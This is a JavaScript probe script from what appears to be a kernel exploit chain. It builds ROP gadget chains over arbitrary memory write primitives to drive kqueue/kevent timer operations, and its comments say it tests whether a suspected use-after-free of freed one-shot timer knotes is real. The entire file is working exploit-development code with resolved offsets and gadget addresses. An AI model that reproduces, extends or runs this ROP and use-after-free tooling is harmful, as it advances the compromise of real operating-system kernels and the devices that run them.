// probe149 — control: does EV_DELETE remove an ACTIVE one-shot -15 knote?
//
// probe148 returned get=2 with victim idents 0x3004/0x3005 active even though
// their 5-change delete+4-add kevents returned 0.  That is either our
// stale-task re-activation (a knote deleted and freed, then activated by the
// queued expiry task via the freed hook) or simply this kernel keeping an
// active one-shot knote in the active queue on delete.
//
// Two cases, both on one kqueue K:
//   A: arm a -15 with a past deadline (tv_sec = -1) -> its task runs and the
//      knote becomes active; sleep 10 ms; EV_DELETE it; GET -> nA.
//   B: arm a -15 with a 99 s deadline (never fires); EV_DELETE it;
//      GET -> nB.
//
//   nA == 0 -> delete removes active knotes; probe148's signal is the UAF.
//   nA >= 1 -> delete leaves active knotes; probe148's signal is not proof.
//   nB == 0 always expected.
const P149_ID_A = 0x3000;
const P149_ID_B = 0x3001;

function poc_run() {
  const t = native_context.targets;
  const b = Number(t.errno_fn) - OFFSETS.lk_errno;
  const S = (rva) => b + rva;
  const backing = native_context.stage.backing;
  const MOV_EDI = native_context.module + 0x25b5a51;

  const KEVENT = S(0x1b4b0);
  const KQUEUE = S(0x1d2d0);

  const m = (n) => {
    const p = malloc(n);
    for (let i = 0; i < n; i++) write8(p + i, 0);
    return p;
  };

  const tsPast = m(16);
  write64(tsPast + 0, -1);
  write64(tsPast + 8, 0);
  const tsLong = m(16);
  write64(tsLong + 0, 99);
  write64(tsLong + 8, 0);
  const tsZero = m(16);
  write64(tsZero + 0, 0);
  write64(tsZero + 8, 0);
  const tsSleep = m(16);
  write64(tsSleep + 0, 0);
  write64(tsSleep + 8, 10000000n); // 10 ms

  const chAt = (cbase, i, ident, filter, flags, fflags, data, udata) => {
    const p = cbase + i * 0x20;
    write64(p + 0, ident);
    write16(p + 8, filter);
    write16(p + 10, flags);
    write32(p + 12, fflags);
    write64(p + 16, data);
    write64(p + 24, udata);
  };

  const addA = m(0x20);
  chAt(addA, 0, P149_ID_A, -15, 0x1 | 0x10, 0, tsPast, 0);
  const delA = m(0x20);
  chAt(delA, 0, P149_ID_A, -15, 0x2, 0, 0, 0);
  const addB = m(0x20);
  chAt(addB, 0, P149_ID_B, -15, 0x1 | 0x10, 0, tsLong, 0);
  const delB = m(0x20);
  chAt(delB, 0, P149_ID_B, -15, 0x2, 0, 0, 0);

  const evA = m(0x60);
  const evB = m(0x60);

  const calls = [];
  const nextSlot = () => backing + RESULT_OFF + (calls.length + 1) * 8;

  const kSlot = nextSlot();
  calls.push({ address: KQUEUE, args: [], tag: 'kq' });

  const chg = (ptr, n, tag, store) => {
    const slot = store ? nextSlot() : undefined;
    const w = [
      t.pop_rdi, kSlot, MOV_EDI,
      t.pop_rsi, ptr,
      t.pop_rdx, n,
      t.pop_rcx, 0,
      KEVENT,
    ];
    if (store) w.push(t.pop_rdi, slot, t.store_rax);
    calls.push({ raw: w, tag });
  };
  const get = (ev, tag) => {
    const slot = nextSlot();
    calls.push({
      raw: [
        t.pop_rdi, kSlot, MOV_EDI,
        t.pop_rsi, 0,
        t.pop_rdx, 0,
        t.pop_rcx, ev,
        t.pop_r8, 4,
        t.pop_r9, tsZero,
        KEVENT,
        t.pop_rdi, slot, t.store_rax,
      ],
      tag,
    });
  };

  calls.push({ raw: [t.pop_r8, 0, t.pop_r9, 0], tag: 'zero89' });

  // Case A: past-deadline timer, let its task run, then delete.
  chg(addA, 1, 'addA', true);
  calls.push({
    raw: [t.pop_rax, 240, t.pop_rdi, tsSleep, t.pop_rsi, 0, t.syscall_wrapper],
    tag: 'sleep',
  });
  chg(delA, 1, 'delA', true);
  get(evA, 'getA');

  // Case B: armed 99 s timer, delete while still armed.
  chg(addB, 1, 'addB', true);
  chg(delB, 1, 'delB', true);
  get(evB, 'getB');

  calls.push({ address: t.errno_fn, args: [], tag: 'errno' });

  globalThis.PROBE_OUTPUTS = [
    { tag: 'evA', addr: evA, length: 64 },
    { tag: 'evB', addr: evB, length: 64 },
  ];
  return calls;
}
